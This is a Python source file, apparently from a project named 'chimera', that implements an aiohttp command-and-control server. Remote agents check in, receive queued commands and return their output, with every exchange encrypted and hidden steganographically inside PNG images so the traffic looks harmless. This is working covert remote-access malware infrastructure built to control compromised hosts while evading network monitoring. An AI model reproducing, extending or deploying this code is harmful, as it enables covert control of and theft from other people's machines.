"""aiohttp-based C2 HTTP server for agent communication.

Runs as a background asyncio task alongside the Textual event loop.
All agent communication uses PNG images carrying steganographic payloads.
"""

from __future__ import annotations

import asyncio
import io
import json
import logging
from pathlib import Path
from typing import Any, Callable, Coroutine, Optional

from aiohttp import web
from PIL import Image

from chimera import crypto, stego
from chimera.database import Database

logger = logging.getLogger("chimera.http")

# Shared encryption key (in production this would be injected securely)
_KEY: bytes = b""
CARRIER_PATH = Path(__file__).resolve().parent.parent.parent / "assets" / "carrier.png"


EventCallback = Callable[[str, dict[str, Any]], Coroutine[Any, Any, None]]


class C2Server:
    """Lightweight HTTP server for agent beacon/tasking."""

    def __init__(
        self,
        db: Database,
        host: str = "0.0.0.0",
        port: int = 8443,
        key: Optional[bytes] = None,
        on_event: Optional[EventCallback] = None,
    ) -> None:
        self.db = db
        self.host = host
        self.port = port
        self.key = key or crypto.generate_key()
        self._on_event = on_event
        self._app = web.Application()
        self._runner: Optional[web.AppRunner] = None
        self._setup_routes()

    def _setup_routes(self) -> None:
        self._app.router.add_post("/beacon", self._handle_beacon)
        self._app.router.add_get("/task/{agent_id}", self._handle_task)
        self._app.router.add_post("/result/{agent_id}", self._handle_result)

    async def _emit(self, event: str, data: dict[str, Any]) -> None:
        if self._on_event:
            try:
                await self._on_event(event, data)
            except Exception:
                logger.exception("Event callback error")

    # ── Route handlers ───────────────────────────────────────────────

    async def _handle_beacon(self, request: web.Request) -> web.Response:
        """Agent check-in.  Body is a PNG with embedded JSON heartbeat."""
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)
            payload = json.loads(crypto.decrypt(encrypted, self.key))

            agent_id = payload["id"]
            hostname = payload.get("hostname", "unknown")
            ip = request.remote or "0.0.0.0"
            os_info = payload.get("os", "unknown")

            existing = await self.db.get_agent(agent_id)
            agent = await self.db.register_agent(agent_id, hostname, ip, os_info)

            if existing is None:
                await self._emit("new_session", {
                    "id": agent_id,
                    "hostname": hostname,
                    "ip": ip,
                    "os": os_info,
                })
            else:
                await self._emit("heartbeat", {"id": agent_id})

            return web.Response(status=200, text="OK")

        except Exception as exc:
            logger.exception("Beacon error")
            return web.Response(status=400, text=str(exc))

    async def _handle_task(self, request: web.Request) -> web.Response:
        """Return the next pending command embedded in a carrier image."""
        agent_id = request.match_info["agent_id"]
        await self.db.update_heartbeat(agent_id)

        cmd = await self.db.pop_command(agent_id)
        if cmd is None:
            # No pending command — return a 204
            return web.Response(status=204)

        cmd_id, command = cmd
        task_payload = json.dumps({"cmd_id": cmd_id, "command": command}).encode()
        encrypted = crypto.encrypt(task_payload, self.key)

        # Embed into carrier image
        carrier = _load_carrier()
        stego_img = stego.embed(carrier, encrypted)

        buf = io.BytesIO()
        stego_img.save(buf, format="PNG")
        buf.seek(0)

        await self._emit("task_sent", {
            "agent_id": agent_id,
            "cmd_id": cmd_id,
            "command": command,
        })

        return web.Response(
            body=buf.read(),
            content_type="image/png",
        )

    async def _handle_result(self, request: web.Request) -> web.Response:
        """Receive command output from an agent (stego PNG)."""
        agent_id = request.match_info["agent_id"]
        try:
            body = await request.read()
            img = Image.open(io.BytesIO(body))
            encrypted = stego.extract(img)
            payload = json.loads(crypto.decrypt(encrypted, self.key))

            cmd_id = payload["cmd_id"]
            output = payload.get("output", "")

            await self.db.complete_command(cmd_id, output)
            await self.db.update_heartbeat(agent_id)

            await self._emit("result_received", {
                "agent_id": agent_id,
                "cmd_id": cmd_id,
                "output": output,
            })

            return web.Response(status=200, text="OK")

        except Exception as exc:
            logger.exception("Result receive error")
            return web.Response(status=400, text=str(exc))

    # ── Lifecycle ────────────────────────────────────────────────────

    async def start(self) -> None:
        self._runner = web.AppRunner(self._app)
        await self._runner.setup()
        site = web.TCPSite(self._runner, self.host, self.port)
        await site.start()
        logger.info("C2 server listening on %s:%d", self.host, self.port)

    async def stop(self) -> None:
        if self._runner:
            await self._runner.cleanup()


def _load_carrier() -> Image.Image:
    """Load or generate a default carrier image."""
    if CARRIER_PATH.exists():
        return Image.open(CARRIER_PATH).convert("RGB")
    # Generate a 512x512 gradient as fallback
    img = Image.new("RGB", (512, 512))
    pixels = []
    for y in range(512):
        for x in range(512):
            pixels.append((
                (x + y) % 256,
                (x * 2 + y) % 256,
                (y * 2 + x) % 256,
            ))
    img.putdata(pixels)
    return img


def generate_carrier_image(path: Path = CARRIER_PATH) -> None:
    """Generate a default carrier image and save it to disk."""
    path.parent.mkdir(parents=True, exist_ok=True)
    img = _load_carrier()
    img.save(path, "PNG")
